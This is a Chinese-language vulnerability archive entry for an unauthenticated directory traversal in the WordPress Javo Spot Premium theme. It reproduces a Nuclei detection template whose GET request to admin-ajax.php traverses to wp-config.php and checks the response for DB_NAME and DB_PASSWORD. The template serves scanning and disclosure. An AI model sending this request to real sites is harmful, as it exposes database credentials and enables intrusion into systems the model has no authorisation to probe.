---
title: 'wp-spot-premium-lfi: WordPress Javo Spot Premium Theme - Unauthenticated Directory Traversal'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Javo Spot Premium Theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-spot-premium-lfi.yaml
biupoc_url: https://poc.biu.life/ti/_nTlCFdud6tb6sy76mDUyTgRbBK7w1MjWLMkWVa8gae35Oi-Lg9qZBylaOw_xtlTK5-55CRLmilHT76ltNK_mO6hHEHaijIRYNxgXjMwRX6FkgZS60MVw7x3OooOoMZU1K2vNLv7Mh70Ew
references:
- https://wpscan.com/vulnerability/2d465fc4-d4fa-43bb-9c0d-71dcc3ee4eab/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/javo-spot/javo-spot-300-directory-traversal
- https://s4e.io/tools/wordpress-javo-spot-premium-theme-local-file-inclusion
- https://wordpressify.ru/2018/09/javo-themes-spot-lfi-vulnerability/
- https://vulners.com/openvas/OPENVAS:1361412562310117055
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/javo-spot
---

# wp-spot-premium-lfi: WordPress Javo Spot Premium Theme - Unauthenticated Directory Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_nTlCFdud6tb6sy76mDUyTgRbBK7w1MjWLMkWVa8gae35Oi-Lg9qZBylaOw_xtlTK5-55CRLmilHT76ltNK_mO6hHEHaijIRYNxgXjMwRX6FkgZS60MVw7x3OooOoMZU1K2vNLv7Mh70Ew) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Javo Spot Premium Theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Javo Spot Premium Theme `wp-config` was discovered via local file inclusion. This file is remotely accessible and its content available for reading.

## PoC

```yaml
id: wp-spot-premium-lfi

info:
  name: WordPress Javo Spot Premium Theme - Unauthenticated Directory Traversal
  author: dhiyaneshDk
  severity: high
  description: WordPress Javo Spot Premium Theme `wp-config` was discovered via local file inclusion. This file is remotely accessible and its content available for reading.
  reference:
    - https://wpscan.com/vulnerability/2d465fc4-d4fa-43bb-9c0d-71dcc3ee4eab
    - https://codeseekah.com/2017/02/09/javo-themes-spot-lfi-vulnerability/
  metadata:
    max-request: 1
  tags: wordpress,backup,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-admin/admin-ajax.php?jvfrm_spot_get_json&fn=../../wp-config.php&callback=jQuery'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f5af523c9d88f8ee4de2137aad9e3117843fc73ab8e00671c34c6f8bdabd2eaa022071aa91dac8d895657615d55a06f5bb966c8299bb1946a76b2e2f74671ffa9697:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-spot-premium-lfi-wordpress-javo-spot-premium-theme-unauthenticated-directory-traversal.yaml`](../../pocs/2025/2025_wp-spot-premium-lfi-wordpress-javo-spot-premium-theme-unauthenticated-directory-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-spot-premium-lfi.yaml
- https://wpscan.com/vulnerability/2d465fc4-d4fa-43bb-9c0d-71dcc3ee4eab/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/javo-spot/javo-spot-300-directory-traversal
- https://s4e.io/tools/wordpress-javo-spot-premium-theme-local-file-inclusion
- https://wordpressify.ru/2018/09/javo-themes-spot-lfi-vulnerability/
- https://vulners.com/openvas/OPENVAS:1361412562310117055
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/javo-spot
